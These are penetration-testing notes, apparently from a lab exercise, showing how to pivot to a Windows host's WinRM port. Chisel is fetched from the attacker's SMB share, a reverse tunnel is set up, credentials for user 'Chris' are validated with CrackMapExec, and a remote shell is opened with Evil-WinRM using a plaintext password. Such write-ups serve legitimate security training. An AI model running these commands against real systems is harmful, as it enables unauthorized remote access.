---
description: >-
  Offensive security notes for Port Forwarding Pivot (5985 WinRM), with
  practical commands, exploitation workflow, validation steps, and pentesting
  context.
icon: check-to-slot
layout:
  width: default
  title:
    visible: true
  description:
    visible: false
  tableOfContents:
    visible: true
  outline:
    visible: true
  pagination:
    visible: false
  metadata:
    visible: true
  tags:
    visible: true
  actions:
    visible: true
---

# Port Forwarding Pivot (5985 WinRM)

## Chisel

{% embed url="https://github.com/jpillora/chisel/releases" %}

**Downloading and preparing files:**\
We downloaded the compressed **Chisel** files, namely:

* `chisel-linux`
* `chisel-windows.exe`

{% embed url="https://github.com/jpillora/chisel/releases/download/v1.10.1/chisel_1.10.1_linux_amd64.gz" %}

{% embed url="https://github.com/jpillora/chisel/releases/download/v1.10.1/chisel_1.10.1_windows_amd64.gz" %}

After extracting the files, transfer the **Chisel** binary to the Windows target:

```bash
copy \\10.10.14.3\smb\chisel-windows.exe chisel-windows.exe
```

<figure><img src="../../.gitbook/assets/image (2493).png" alt=""><figcaption></figcaption></figure>

**Listening on the attacking machine with Chisel:**\
Launch **Chisel** in server mode on the attacking machine on port 8888:

```bash
./chisel-linux server -p 8888 -reverse
```

Then, on the Windows machine, execute **Chisel** in client mode and forward port 5985 back to the attacking machine:

```bash
chisel-windows.exe client 10.10.14.3:8888 R:5985:127.0.0.1:5985
```

<figure><img src="../../.gitbook/assets/{67FDA5FA-CB70-4448-A6D8-C4DFFDA14342}.png" alt=""><figcaption></figcaption></figure>

**Checking port forwarded with `lsof`:**\
We have already verified that the port 5985 is well displayed after the redirection with the command:

<figure><img src="../../.gitbook/assets/image (2494).png" alt=""><figcaption></figcaption></figure>

**Connection with WinRM:**\
We now used **CrackMapExec** to test the connection via **WinRM** on port 5985 redirected:

```bash
crackmapexec winrm 10.10.14.3 -u 'Chris' -p '36mEAhz/B8xQ~2VM'
```

* The **pwned** marker confirms that the credentials can access the machine through WinRM.

<figure><img src="../../.gitbook/assets/{7D3C96BD-38E1-4A27-ABBD-256E01F7E278}.png" alt=""><figcaption></figcaption></figure>

**Final connection with Evil-WinRM:**\
Finally, we used **Evil-WinRM** to get a remote shell as **Chris**:

```bash
evil-winrm -i 10.10.14.3 -u 'Chris' -p '36mEAhz/B8xQ~2VM'
```
